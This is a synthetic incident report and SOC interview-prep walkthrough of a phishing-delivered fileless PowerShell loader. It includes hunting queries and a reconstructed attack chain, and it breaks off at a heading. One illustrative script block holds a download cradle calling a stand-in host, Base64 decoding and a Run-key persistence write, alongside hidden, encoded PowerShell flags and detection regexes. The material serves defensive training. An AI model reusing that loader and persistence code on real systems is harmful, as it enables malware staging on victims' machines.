# Incident Report & Full SOC L3/L4 Walkthrough: Fileless PowerShell Malware via Phishing (`INC-2026-0142`)

- **Incident ID:** `INC-2026-0142`
- **Severity:** `Critical – P1`
- **Category:** Phishing → Office Macro / Script Execution → Fileless PowerShell Loader → Attempted Registry Persistence
- **Primary Stack:** CrowdStrike Falcon (EDR / LogScale CQL / RTR), Splunk Enterprise Security (SPL / CIM), Proofpoint ATP/TAP
- **Additional Telemetry Cross-Checked:** Sysmon, Windows Security / PowerShell / Defender / AMSI, Proxy (SWG), NGFW, DNS, Zeek/NDR, AD / Entra ID / VPN, MDE (KQL equivalent), Sandbox / TI, DFIR (Velociraptor / KAPE / Volatility 3)
- **Framework Alignment:** NIST SP 800-61r2 (PICERL) & MITRE ATT&CK v15
- **Status:** Contained, Eradicated & Detection-Engineered

> [!IMPORTANT]
> **Disclosure & Integrity Note:** This is a **synthetic, technically realistic enterprise incident reconstruction** built for SOC Tier 3/4 and Senior Incident Response interview preparation. All timestamps, hostnames, usernames, IPs (`198.51.100.0/24` per RFC 5737), domains (`*-example.com` per RFC 2606), message IDs, and log snippets are illustrative and **do not** represent real employer telemetry or a confidential incident. Every IOC below is intentionally defanged (`hxxps://`, `[.]`) for safe handling.

---

## 1. Executive Summary (60-Second Brief)

At **09:00:12 local time**, a Finance user (`j.smith`) received an invoice-themed phishing email (`MSG-8F32A91`) from `billing@vendor-example[.]com` containing both an embedded URL (`hxxps://invoice-review-example[.]com/verify`) and a macro-enabled Word attachment (`Invoice_December.docm`). Proofpoint initially delivered the message before retrospectively flipping the verdict to **Malicious**. Following user interaction (`09:05:41`–`09:06:03`), `WINWORD.EXE` spawned an obfuscated `powershell.exe` child process that retrieved and Base64-decoded a secondary payload in memory over HTTPS (`198.51.100[.]25:443`) and attempted to establish user-level Run-key persistence (`HKCU\...\Run\Updater`).

CrowdStrike Falcon alerted on suspicious PowerShell execution at **09:12:30**. Cross-tool correlation across Falcon, Proofpoint TAP, Splunk (Windows/PowerShell/Sysmon), Proxy, Firewall, DNS, NDR, and Identity telemetry confirmed **single-host execution with attempted persistence**, **no observed LSASS credential dumping**, **no WMI event subscription persistence**, and **no lateral movement**. The endpoint was network-contained via Falcon at **09:20**, malicious emails were purged fleet-wide via Proofpoint/email security, user credentials/sessions were rotated, IOCs were blocked across perimeter controls, and three new behavioral detections plus hardening recommendations were shipped.

---

## 2. Incident Metadata & Scope

| Attribute | Investigation Details |
| :--- | :--- |
| **Affected User** | `j.smith` (`j.smith@company[.]example`, Finance) |
| **Hostname / Role** | `FIN-LAP-0241` (Corporate Finance Laptop, Windows 11) |
| **Internal IP** | `10.20.14.25` (verified against DHCP / VPN / Falcon) |
| **Initial Access** | Phishing email (`MSG-8F32A91`) — URL + `Invoice_December.docm` |
| **Execution Chain** | `WINWORD.EXE` (PID `3104`) → `powershell.exe` (PID `4820`) |
| **Suspicious Domain** | `invoice-review-example[.]com` (RFC 2606 example domain) |
| **Remote IP / Port** | `198.51.100[.]25:443` (TCP/HTTPS, RFC 5737 example IP) |
| **Primary Detection** | CrowdStrike Falcon `ldt-2026-00142` (High — Suspicious PowerShell Execution) |
| **Persistence Attempt** | `HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater` → `%APPDATA%\Microsoft\Windows\Updater.exe` *(hybrid fileless-to-disk stage)* |
| **Blast Radius** | 1 confirmed executed endpoint; scope other Proofpoint recipients separately |

### End-to-End Attack Chain

```mermaid
flowchart LR
    A["09:00:12<br/>Proofpoint ATP<br/>Email Delivered<br/>MSG-8F32A91"] --> B["09:05:41<br/>URL Click / .docm<br/>(Verify via MotW<br/>& Sysmon 11/15)"]
    B --> C["09:06:03<br/>WINWORD.EXE (3104)<br/>spawns<br/>powershell.exe (4820)"]
    C --> D["09:06:08<br/>PS 4104 / 4103<br/>WebClient + Base64<br/>In-Memory Loader"]
    D --> E["09:06:12<br/>Sysmon 22 / DNS<br/>Resolves Domain<br/>to 198.51.100[.]25"]
    E --> F["09:06:15<br/>Sysmon 3 / Proxy / FW<br/>GET /payload (HTTP 200)<br/>18.6 KB In"]
    F --> G["09:07:02<br/>Sysmon 13 / Falcon<br/>HKCU Run Key<br/>Updater.exe"]
    G --> H["09:12:30<br/>SOC Triage<br/>Falcon + Splunk<br/>Correlation"]
    H --> I["09:20:00+<br/>Containment<br/>Isolate, Purge, Hunt,<br/>Revoke & Harden"]
```

### Why This Is Classified as "Fileless Malware" (On-Disk vs. In-Memory)

"Fileless" does **not** mean zero files ever touched the endpoint — almost every real-world fileless attack starts with a trigger lure. It means the **actual malicious stage-2 payload runs in memory inside a legitimate Windows process** without dropping a traditional executable (`.exe`/`.dll`) to disk to execute:

| Component | On Disk or In Memory? | Role |
| :--- | :--- | :--- |
| **`Invoice_December.docm`** | File on disk | Initial delivery / trigger lure (macro only — not the stage-2 binary) |
| **`WINWORD.EXE` → `powershell.exe`** | Legitimate OS binaries | Living-off-the-Land binaries (LOLBins) already trusted on Windows |
| **`WebClient.DownloadString(...)`** | **In memory** | Fetches `18.6 KB` payload straight into RAM (`$data`) — no `.exe` saved to disk |
| **`FromBase64String(...)` → exec** | **In memory** | Decodes & runs stage-2 payload directly inside `powershell.exe` RAM |
| **`HKCU\...\Run\Updater` → `Updater.exe`** | Registry + disk path | **Stage-2 persistence attempt** — making this a **hybrid** incident *(fileless execution + disk-backed persistence)* |

> [!TIP]
> **How URL Click (`09:05:41`) Links to `WINWORD.EXE` (`09:06:03`) — Never Assume, Always Prove:**
> Clicking an `https://` URL opens a **browser**, not Word directly. Because `MSG-8F32A91` contained *both* a URL and `Invoice_December.docm`, verify which of the three exact paths occurred:
> 1. **Scenario A — Direct Causal Link (Browser Download / HTML Smuggling):** `09:05:41` click → `GET /verify` → landing page serves `Invoice_December.docm` (or assembles it client-side via JS) → saved to `Downloads\` with MotW (`ZoneId=3`) → user opens it → `WINWORD.EXE` executes macro at `09:06:03`.
> 2. **Scenario B — Parallel Dual-Delivery Lure (Same Email, Not Parent→Child):** User clicks `/verify` (e.g., blank/fake portal), then returns to Outlook and opens the attached `Invoice_December.docm` from `Content.Outlook\...` (`OUTLOOK.EXE` spawns `WINWORD.EXE`). Both events share the same email and attacker domain.
> 3. **Scenario C — Office URI Protocol Handler (`ms-word:ofe|u|...`):** Landing page invokes `WINWORD.EXE` directly against a remote URL (visible in `WINWORD.EXE` `CommandLine`).

| Proof Artifact | Scenario A (URL Download) | Scenario B (Outlook Attachment) | Scenario C (Office URI) |
| :--- | :--- | :--- | :--- |
| **Sysmon EID `15` (`Zone.Identifier` MotW)** | `HostUrl` / `ReferrerUrl` = `invoice-review-example[.]com` | `HostUrl` = `about:internet` / sender temp path | No local `.docm` drop required |
| **Sysmon EID `11` (`TargetFilename`)** | `C:\Users\j.smith\Downloads\Invoice_December.docm` | `...\INetCache\Content.Outlook\...\Invoice_December.docm` | Remote URL cached by Word |
| **Proxy Logs (`src_ip=10.20.14.25`)** | `GET /verify` followed by `.docm` / JS dropper | `GET /verify` returns HTML only; no `.docm` download | `WINWORD.EXE` User-Agent fetches `.docm`/`.dotm` |
| **Browser History SQLite** | Shows `/verify` + Downloads table entry | Shows `/verify` visit only (no download) | Redirect / protocol launch |
| **`WINWORD.EXE` Parent & CommandLine** | `msedge.exe` / `chrome.exe` / `explorer.exe` + `Downloads\` | `OUTLOOK.EXE` + `Content.Outlook\` | Remote URL directly in `CommandLine` |

### Exact CrowdStrike Falcon Process Trees (All 3 Scenarios)

#### Scenario A — Direct Causal Link (Browser Download / HTML Smuggling from `/verify`)
```text
OUTLOOK.EXE  (PID 1980)
  └── msedge.exe  (PID 2410)  [CommandLine: "...msedge.exe" "hxxps://invoice-review-example[.]com/verify"]
        ├── [DnsRequest]          invoice-review-example[.]com -> 198.51.100[.]25
        ├── [NetworkConnectIP4]   198.51.100[.]25:443 (TCP)
        └── [FileWritten]         C:\Users\j.smith\Downloads\Invoice_December.docm  (+ Zone.Identifier MotW = ZoneId=3)

explorer.exe  (PID 1420)          <-- Separate Falcon root if user opened from File Explorer / Downloads!
  └── WINWORD.EXE  (PID 3104)     [CommandLine: "...WINWORD.EXE" /n "C:\Users\j.smith\Downloads\Invoice_December.docm"]
        └── powershell.exe  (PID 4820)  <-- [ALERT: ldt-2026-00142 · HIGH]
              [CommandLine: powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand <BASE64_UTF16LE>]
              ├── [ScriptControlScanTelemetry]  WebClient.DownloadString + FromBase64String
              ├── [DnsRequest]                  invoice-review-example[.]com -> 198.51.100[.]25  (09:06:12)
              ├── [NetworkConnectIP4]           198.51.100[.]25:443  (09:06:15 · GET /payload)
              └── [AsepValueUpdate]             HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater
                                                -> C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe  (09:07:02)
```
*(Falcon UI nuance: if the user clicked the **Downloads popup inside Edge**, Edge may spawn `WINWORD.EXE` directly; if double-clicked in File Explorer, link the two roots via `FileWritten` + `Zone.Identifier` / `Sysmon 15` + timestamps.)*

#### Scenario B — Parallel Dual-Delivery Lure (Clicked `/verify`, Then Opened Email Attachment)
```text
OUTLOOK.EXE  (PID 1980)
  │
  ├── [Branch 1 — 09:05:41 · User clicked /verify URL]
  │     └── msedge.exe  (PID 2410)  [CommandLine: "...msedge.exe" "hxxps://invoice-review-example[.]com/verify"]
  │           ├── [DnsRequest]          invoice-review-example[.]com -> 198.51.100[.]25
  │           └── [NetworkConnectIP4]   198.51.100[.]25:443  (fake invoice page / HTML only — NO .docm download!)
  │
  └── [Branch 2 — 09:06:01 · User opened Invoice_December.docm directly from Outlook]
        ├── [FileWritten]         C:\Users\j.smith\AppData\Local\Microsoft\Windows\INetCache\Content.Outlook\<ID>\Invoice_December.docm
        └── WINWORD.EXE  (PID 3104)  [CommandLine: "...WINWORD.EXE" /n "...\Content.Outlook\<ID>\Invoice_December.docm"]
              └── powershell.exe  (PID 4820)  <-- [ALERT: ldt-2026-00142 · HIGH]
                    [CommandLine: powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand <BASE64_UTF16LE>]
                    ├── [ScriptControlScanTelemetry]  WebClient.DownloadString + FromBase64String
                    ├── [DnsRequest]                  invoice-review-example[.]com -> 198.51.100[.]25  (09:06:12)
                    ├── [NetworkConnectIP4]           198.51.100[.]25:443  (09:06:15 · GET /payload)
                    └── [AsepValueUpdate]             HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater
                                                      -> C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe  (09:07:02)
```

#### Scenario C — Office URI Protocol Handler (`ms-word:ofe|u|...`)
```text
OUTLOOK.EXE  (PID 1980)
  └── msedge.exe  (PID 2410)  [CommandLine: "...msedge.exe" "hxxps://invoice-review-example[.]com/verify"]
        ├── [DnsRequest]          invoice-review-example[.]com -> 198.51.100[.]25
        ├── [NetworkConnectIP4]   198.51.100[.]25:443  (redirects to ms-word:ofe|u|hxxps://invoice-review-example[.]com/Invoice_December.docm)
        └── protocolhandler.exe  (PID 2890)   [Note: may also appear directly as msedge.exe -> WINWORD.EXE]
              └── WINWORD.EXE  (PID 3104)     [CommandLine: "...WINWORD.EXE" "hxxps://invoice-review-example[.]com/Invoice_December.docm"]
                    ├── [NetworkConnectIP4]   198.51.100[.]25:443  (Word itself fetches remote .docm / template!)
                    └── powershell.exe  (PID 4820)  <-- [ALERT: ldt-2026-00142 · HIGH]
                          [CommandLine: powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand <BASE64_UTF16LE>]
                          ├── [ScriptControlScanTelemetry]  WebClient.DownloadString + FromBase64String
                          ├── [DnsRequest]                  invoice-review-example[.]com -> 198.51.100[.]25  (09:06:12)
                          ├── [NetworkConnectIP4]           198.51.100[.]25:443  (09:06:15 · GET /payload)
                          └── [AsepValueUpdate]             HKCU\Software\Microsoft\Windows\CurrentVersion\Run\Updater
                                                            -> C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe  (09:07:02)
```

| Falcon Tree Signal | Scenario A (Browser Download) | Scenario B (Outlook Attachment) | Scenario C (Office URI) |
| :--- | :--- | :--- | :--- |
| **`WINWORD.EXE` Parent** | `explorer.exe` (or `msedge.exe`) | `OUTLOOK.EXE` | `protocolhandler.exe` / `msedge.exe` |
| **Path in `CommandLine`** | `Downloads\Invoice_December.docm` | `INetCache\Content.Outlook\...\Invoice_December.docm` | `hxxps://invoice-review-example[.]com/...` |
| **Who Connects to `198.51.100[.]25`?** | `msedge.exe` + `powershell.exe` | `msedge.exe` + `powershell.exe` | `msedge.exe` + **`WINWORD.EXE`** + `powershell.exe` |

---

## 3. Reconstructed Timeline (All Sources Correlated)

| Local Time | Source / Tool | Event / ID | Key Observation |
| :--- | :--- | :--- | :--- |
| `09:00:12` | Proofpoint ATP | Message Delivered | `billing@vendor-example[.]com` → `j.smith@company[.]example`, Subject: *Urgent: Updated Invoice Payment Details*, Attachment: `Invoice_December.docm` |
| `09:05:41` | Proofpoint TAP | Click Permitted | User clicked `hxxps://invoice-review-example[.]com/verify` (verdict not yet malicious at click time) |
| `09:06:01` | Sysmon / Browser | EID 11 / EID 15 | Verify file creation path & `Zone.Identifier` ADS (`HostUrl` / `ReferrerUrl`) on `Invoice_December.docm` |
| `09:06:03` | Falcon + Splunk | `ProcessRollup2` / EID `4688` / Sysmon `1` | `WINWORD.EXE` (PID `3104`) spawned `powershell.exe` (PID `4820`) with obfuscated arguments |
| `09:06:08` | Splunk PowerShell | EID `400` / `4104` / `4103` | Script Block & Module logs show `System.Net.WebClient.DownloadString` + `FromBase64String` |
| `09:06:12` | Sysmon + Core DNS | EID `22` / DNS Query | `powershell.exe` (PID `4820`) queried `invoice-review-example[.]com` → `198.51.100[.]25` |
| `09:06:15` | Falcon + Sysmon + Proxy + FW | `NetworkConnectIP4` / EID `3` / HTTP `200` | Outbound TCP/443 to `198.51.100[.]25`; Proxy `GET /payload`, `850 B` out / `18,600 B` in, *Newly Observed / Uncategorized* |
| `09:07:02` | Sysmon + Falcon | EID `13` / `AsepValueUpdate` | `powershell.exe` wrote `HKCU\...\Run\Updater` → `C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe` |
| `09:12:30` | CrowdStrike Falcon | `ldt-2026-00142` | SOC L3 triaged High-severity alert, opened Splunk & Proofpoint pivots |
| `09:20:00+` | Response / SOAR | Containment | Falcon network isolation, Proofpoint purge, AD/Entra session revoke & reset, perimeter blocks, fleet hunt |

---

## 4. Phishing Email Artifact (Proofpoint Sample)

```text
Message-ID:  MSG-8F32A91
From:        billing@vendor-example[.]com
To:          j.smith@company[.]example
Subject:     Urgent: Updated Invoice Payment Details
Attachment:  Invoice_December.docm
Embedded URL: hxxps://invoice-review-example[.]com/verify
Delivery:    Delivered (09:00:12)
Verdict:     Clean / Undetermined at delivery → Retrospectively updated to MALICIOUS
```

---

## 5. Multi-Tool Investigation & Exact Queries

### 5.1 Tool 1 — CrowdStrike Falcon (EDR, LogScale CQL & RTR)

#### A. Initial Detection Triage (`ldt-2026-00142`)
Reviewed in Falcon Console:
1. Detection name, severity (`High`), MITRE tactic/technique (`T1204.002`, `T1059.001`, `T1027`).
2. Host metadata (`FIN-LAP-0241`, Agent ID / `aid`, OS build, local/external IP, sensor version, RFM/health status).
3. Prevention policy mode (`Detect` vs `Prevent` — verify why script was detected rather than killed).
4. Full process tree (`WINWORD.EXE` PID `3104` → `powershell.exe` PID `4820`), parent/child command lines, SHA256, signer validity, and privilege/integrity level.
5. Inline network connections, DNS requests, written files, registry modifications, and **Related Detections** on the same host.

#### B. Falcon LogScale / Advanced Event Search (CQL)

> [!NOTE]
> **Cross-Tool PID Correlation Rule (Critical in Interviews):**
> - **Windows 4688** reports `ProcessId` / `ParentProcessId` in **hexadecimal** (e.g., `0x12d4` = `4820`).
> - **Sysmon & PowerShell 4104** report `ProcessId` in **decimal** (`4820`), and Sysmon adds globally unique `ProcessGuid`.
> - **CrowdStrike Falcon** uses a unique 64-bit `TargetProcessId` / `ContextProcessId` per process execution (to avoid PID reuse collisions) and stores the OS PID separately in `RawProcessId`. Always join Falcon events on `ContextProcessId = TargetProcessId`, not just OS PID!

**1. Process creation & obfuscated PowerShell (`ProcessRollup2`):**
```cql
#event_simpleName=ProcessRollup2 ComputerName="FIN-LAP-0241"
| ImageFileName=/.*(powershell|pwsh|cmd|wscript|cscript|mshta|rundll32|regsvr32)\.exe/i
| table([@timestamp, aid, ComputerName, UserName, ParentBaseFileName,
    ParentProcessId, TargetProcessId, RawProcessId, ImageFileName,
    CommandLine, SHA256HashData, IntegrityLevel])
| sort(@timestamp, order=asc)
```

**2. Process-to-network correlation (`NetworkConnectIP4` & `DnsRequest`):**
```cql
#event_simpleName=/(NetworkConnectIP4|DnsRequest)/ ComputerName="FIN-LAP-0241"
| (RemoteAddressIP4="198.51.100.25" OR DomainName=/invoice-review-example\.com/i)
| table([@timestamp, #event_simpleName, ComputerName, ContextProcessId,
    ContextBaseFileName, DomainName, RemoteAddressIP4, RemotePort, Protocol])
| sort(@timestamp, order=asc)
```

**3. Registry persistence & ASEP modifications (`AsepValueUpdate` / `RegGenericValueUpdate`):**
```cql
#event_simpleName=/(AsepValueUpdate|RegGenericValueUpdate)/ ComputerName="FIN-LAP-0241"
| RegObjectName=/CurrentVersion\\(Run|RunOnce)/i
| table([@timestamp, #event_simpleName, ComputerName, UserName,
    ContextBaseFileName, ContextProcessId, RegObjectName, RegValueName, RegStringValue])
| sort(@timestamp, order=asc)
```

**4. Fileless / in-memory injection, script scanning & suspicious file writes:**
```cql
#event_simpleName=/(ScriptControlScanTelemetry|ReflectiveDotNetModuleLoad|ProcessInjected|ModuleLoad|PeFileWritten|NewExecutableWritten)/
  ComputerName="FIN-LAP-0241"
| table([@timestamp, #event_simpleName, ComputerName, ContextBaseFileName,
    ContextProcessId, TargetFileName, SHA256HashData, ScriptContent])
| sort(@timestamp, order=asc)
```

**5. Fleet-wide IOC hunt across all endpoints (`aid` scoping):**
```cql
(#event_simpleName=DnsRequest DomainName=/invoice-review-example\.com/i)
OR (#event_simpleName=NetworkConnectIP4 RemoteAddressIP4="198.51.100.25")
OR (#event_simpleName=ProcessRollup2 CommandLine=/(invoice-review-example|Updater\.exe|FromBase64String)/i)
OR (#event_simpleName=AsepValueUpdate RegStringValue=/AppData\\Roaming\\Microsoft\\Windows\\Updater\.exe/i)
| groupBy([ComputerName, #event_simpleName], function=([count(), collect([UserName, ContextBaseFileName, RemoteAddressIP4, DomainName])]))
```

*(Syntax note: field names and event sets vary slightly across Falcon schema versions — e.g., `ScriptControlScanInfo` vs `ScriptControlScanTelemetry`, `TargetProcessId` vs `ContextProcessId`.)*

#### C. Falcon Real Time Response (RTR) — Live Triage *(Before Reimaging!)*
After network-containing the host, collect volatile & artifact evidence via read-only RTR commands before deleting anything:
```powershell
# Verify running processes & network sockets (confirm beacon stopped)
ps
netstat

# Inspect persistence key & check whether referenced binary exists on disk
reg query "HKU"   # resolve j.smith's SID first, then query HKU\<SID>\Software\Microsoft\Windows\CurrentVersion\Run
ls "C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\"
filehash "C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe"

# Check Mark-of-the-Web (Zone.Identifier ADS) on the Word doc
runscript -Raw=```Get-Content -Path "C:\Users\j.smith\Downloads\Invoice_December.docm" -Stream Zone.Identifier -ErrorAction SilentlyContinue```

# Check PowerShell console history (if interactive) & recent scheduled tasks
cat "C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt"
runscript -Raw=```Get-ScheduledTask | Where-Object {$_.TaskPath -notlike '\Microsoft\*'} | Select-Object TaskName,TaskPath,State,Actions```

# Check local Startup folder & Downloads directory timestamps
ls "C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
ls "C:\Users\j.smith\Downloads"

# Preserve targeted artifact (if Updater.exe exists) for sandbox / YARA analysis
get "C:\Users\j.smith\AppData\Roaming\Microsoft\Windows\Updater.exe"
```

---

### 5.2 Tool 2 — Proofpoint ATP / TAP (Email Security Gateway)

#### A. Smart Search & TAP Console Checks
Searched using Message ID (`MSG-8F32A91`), sender (`billing@vendor-example[.]com`), sender domain (`vendor-example[.]com`), subject, attachment filename/SHA256 (`Invoice_December.docm`), URL (`invoice-review-example[.]com`), and delivery window (`08:30–10:00`).

| Field | Finding |
| :--- | :--- |
| **Message ID** | `MSG-8F32A91` |
| **Sender / Return-Path / Reply-To** | `billing@vendor-example[.]com` *(verify SPF, DKIM, DMARC alignment & spoofing)* |
| **Recipient** | `j.smith@company[.]example` |
| **Attachment** | `Invoice_December.docm` *(check Attachment Defense sandbox report & SHA256)* |
| **URL** | `hxxps://invoice-review-example[.]com/verify` |
| **Initial Delivery Verdict** | Allowed / Not identified as malicious at delivery (`09:00:12`) |
| **Subsequent Verdict** | **Malicious** (retrospective classification) |
| **TAP Click Event** | `clicksPermitted` recorded at `09:05:41` |
| **Campaign & TRAP Status** | Check Campaign ID, other recipients, and whether CLEAR/TRAP auto-quarantined |

#### B. Splunk Query on Ingested Proofpoint TAP / Pod Logs
```spl
index=proofpoint (sourcetype="proofpoint_tap_clicks_permitted" OR sourcetype="proofpoint_tap_messages_delivered" OR sourcetype="proofpoint_pps")
("MSG-8F32A91" OR "vendor-example.com" OR "invoice-review-example.com" OR "Invoice_December.docm")
| table _time sourcetype GUID sender recipient subject url messageParts{}.filename
    threatStatus threatTime clickTime classification action spfResult dkimResult dmarcResult
| sort 0 _time
```

#### C. Proofpoint Recipient & Click Blast-Radius Check
```spl
index=proofpoint (sender="*vendor-example.com" OR url="*invoice-review-example.com*" OR "Invoice_December.docm")
| stats count values(recipient) as recipients
        values(action) as actions
        values(threatStatus) as verdicts
        min(_time) as first_seen max(_time) as last_seen
  by sourcetype sender subject
```
*(Follow-up: coordinate with Email Security to run **TRAP/CLEAR** quarantine & mailbox purge for all delivered copies, and block sender/domain/URL/attachment SHA256.)*

#### D. Bonus Equivalent — Microsoft Defender for Office 365 (KQL)
*(Useful if an interviewer asks how you'd run the exact same email trace in M365/Sentinel.)*
```kql
let TargetDomain = "invoice-review-example.com";
let TargetSender = "vendor-example.com";
EmailEvents
| where Timestamp >= ago(7d)
| where SenderFromDomain has TargetSender or Subject has "Updated Invoice Payment Details"
| join kind=leftouter (
    UrlClickEvents | where Url has TargetDomain | project NetworkMessageId, ClickTime=Timestamp, Url, ActionType, IsClickedThrough
) on NetworkMessageId
| join kind=leftouter (
    EmailAttachmentInfo | project NetworkMessageId, FileName, SHA256, ThreatTypes
) on NetworkMessageId
| project Timestamp, RecipientEmailAddress, SenderFromAddress, Subject, FileName, SHA256, DeliveryAction, Url, ActionType, IsClickedThrough
| order by Timestamp asc
```

---

### 5.3 Tool 3 — Splunk: Windows Security, PowerShell, Defender/AMSI & System Logs

#### Windows Event IDs Used in This Investigation (Quick Reference Table)

| Event ID | Log Channel | Use / What It Detects | Role / Finding in `INC-2026-0142` |
| :--- | :--- | :--- | :--- |
| **`4688`** | Security | Process creation *(with command-line auditing; PID in **hex**)* | **HIT:** `WINWORD.EXE` (`3104`) → `powershell.exe` (`4820`) |
| **`4624` / `4625`** | Security | Successful / failed logon (`Type 2` interactive, `3` network, `10` RDP) | Verified `j.smith` interactive `SubjectLogonId` (`0x1F4A8C`, **not** `0x3E7`) |
| **`4634` / `4648`** | Security | Logoff / explicit credentials used | Ruled out unexpected credential switching / lateral auth |
| **`4672`** | Security | Special privileges assigned to new logon | Ruled out unexpected admin privilege elevation |
| **`4698` / `4702`** | Security | Scheduled Task created / updated | Negative persistence check (**none observed**) |
| **`4768` / `4769` / `4776`** | Security | Kerberos TGT / TGS (watch `0x17` RC4!) / NTLM auth | Negative Kerberoasting / lateral auth check (**none observed**) |
| **`7045`** | System | New Windows service installed | Negative persistence / PsExec check (**none observed**) |
| **`1102` / `104`** | Security / System | Audit log / System log cleared | Anti-forensics tampering check (**none observed**) |
| **`4104`** | PS Operational | **Script Block Logging** *(logs decoded script text!)* | **HIT:** `WebClient.DownloadString` + `FromBase64String` |
| **`4103`** | PS Operational | Module / pipeline execution logging | **HIT:** `WebClient` cmdlet/method & parameter context |
| **`400` / `403` / `800`** | PS Operational / Classic | PowerShell engine start / stop + `EngineVersion` | Session window + **PS v2 downgrade check** (`v2.0` skips `4104` & AMSI!) |
| **`1116` / `1117` / `1118`** | Defender / AMSI | Malware/script detection & remediation action | Checked whether AMSI/Defender flagged or missed the loader |
| **`5001` / `5007`** | Defender | Real-time protection disabled / config changed | Defense-evasion check (**no tampering observed**) |

#### A. Windows Security Event ID `4688` — Process Creation
```spl
index=windows source="WinEventLog:Security" EventCode=4688 Computer="FIN-LAP-0241"
| where match(NewProcessName, "(?i)(powershell|pwsh|cmd|mshta|wscript|cscript|rundll32)\.exe$")
| eval pid_dec=tonumber(replace(ProcessId,"^0x",""), 16),
       ppid_dec=tonumber(replace(ParentProcessId,"^0x",""), 16)
| table _time Computer SubjectUserName SubjectLogonId NewProcessName
    CreatorProcessName ProcessId pid_dec ParentProcessId ppid_dec Process_Command_Line
| sort 0 _time
```

**Illustrative Record:**
```text
Time:               09:06:03
Computer:           FIN-LAP-0241
SubjectUserName:    j.smith
SubjectLogonId:     0x1F4A8C          # Interactive user logon session (verified against EID 4624)
NewProcessName:     C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe
CreatorProcessName: C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE
ProcessId:          0x12D4 (4820)
ParentProcessId:    0x0C20 (3104)
```

> [!WARNING]
> **Interviewer Trap — Watch `SubjectLogonId: 0x3E7`:** Never put `0x3E7` under a regular user's execution without flagging it — **`0x3E7` is `LOCAL SYSTEM`**! For a user-launched Office macro (`j.smith`), `SubjectLogonId` must map to an interactive/remote-interactive logon event (`EventCode=4624`, `LogonType` `2` or `10`, e.g., `0x1F4A8C`). If you *ever* see `0x3E7` spawning `WINWORD.EXE` or user-context PowerShell, treat that as a massive privilege escalation or logging anomaly.

#### B. PowerShell Operational Event ID `4104` — Script Block Logging
```spl
index=windows source="WinEventLog:Microsoft-Windows-PowerShell/Operational" EventCode=4104
Computer="FIN-LAP-0241"
| table _time Computer UserID ProcessID ScriptBlockId MessageNumber MessageTotal Path ScriptBlockText
| sort 0 ScriptBlockId MessageNumber _time
```
**Reconstruct multi-part script blocks safely in Splunk:**
```spl
index=windows EventCode=4104 Computer="FIN-LAP-0241"
| sort 0 ScriptBlockId MessageNumber
| stats list(ScriptBlockText) as FullScript min(_time) as FirstSeen max(MessageTotal) as Parts
  by Computer UserID ProcessID ScriptBlockId
| eval FullScript=mvjoin(FullScript, "")
| where match(FullScript, "(?i)(WebClient|DownloadString|DownloadData|FromBase64String|IEX|Invoke-Expression|Reflection\.Assembly|VirtualAlloc|AmsiUtils|amsiInitFailed)")
```

**Illustrative Outer Command Line (`4688` / Sysmon `1` / Falcon `ProcessRollup2`):**
```text
powershell.exe -NoProfile -NonInteractive -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand <BASE64_UTF16LE_PAYLOAD>
```
*(Attackers frequently shorten or mix-case flags to evade naive rules: `-nop -w hidden -ep bypass -enc ...` or `-ec ...`. Always decode `-EncodedCommand` **offline as UTF-16LE**, e.g., in CyberChef — never pass unknown payloads to PowerShell!)*

| Flag | Purpose |
| :--- | :--- |
| `-NoProfile` (`-nop`) | Skips user profile scripts for fast, predictable execution |
| `-NonInteractive` | Suppresses prompts so hidden execution doesn't hang |
| `-WindowStyle Hidden` (`-w hidden`) | Hides the PowerShell console window from the user |
| `-ExecutionPolicy Bypass` (`-ep bypass`) | Ignores local script-execution policy restrictions |
| `-EncodedCommand` (`-enc`) | Hides stage-2 commands as Base64 (**UTF-16LE**) |

**Illustrative Decoded Stage-2 Script Block (`4104` — Safe, Non-Runnable Educational Example):**
```powershell
# [1] (Optional) Brief sandbox-evasion delay
Start-Sleep -Seconds 5

# [2] (Optional) Basic host fingerprinting before calling C2
$hostInfo = "$env:COMPUTERNAME|$env:USERNAME|$env:USERDOMAIN"

# [3] Remote retrieval over HTTPS (correlates to Sysmon 22 DNS + Proxy GET /payload at 09:06:15)
$client = New-Object System.Net.WebClient
$client.Headers.Add("User-Agent", "Mozilla/5.0 ...")   # Often mimics a browser User-Agent
$data = $client.DownloadString("hxxps://invoice-review-example[.]com/payload")

# [4] Base64 decode 18.6 KB response directly into RAM (no malicious .exe dropped to disk)
$bytes = [System.Convert]::FromBase64String($data)

# [5] In-memory execution pattern (conceptual variants — omitted for safety):
#   - Variant A (Script loader):    decode bytes to text & invoke dynamically (e.g., IEX / Invoke-Expression)
#   - Variant B (.NET loader):      load compiled .NET DLL from RAM via [Reflection.Assembly]::Load($bytes)
#   - Variant C (Unmanaged loader): allocate executable memory via Win32 APIs (VirtualAlloc / CreateThread)

# [6] Hybrid Stage-2 persistence attempt at 09:07:02 (triggers Sysmon 13 / Falcon AsepValueUpdate)
#     Uses HKCU (not HKLM) because j.smith is a standard Finance user without local admin rights
$targetPath = "$env:APPDATA\Microsoft\Windows\Updater.exe"
# [IO.File]::WriteAllBytes($targetPath, $stage2Bytes)   # Only if stage 2 dropped a secondary binary
Set-ItemProperty `
  -Path "HKCU:\Software\Microsoft\Windows\CurrentVersion\Run" `
  -Name "Updater" `
  -Value $targetPath
```

**Other Download Cradles & Obfuscation Patterns to Hunt For:**
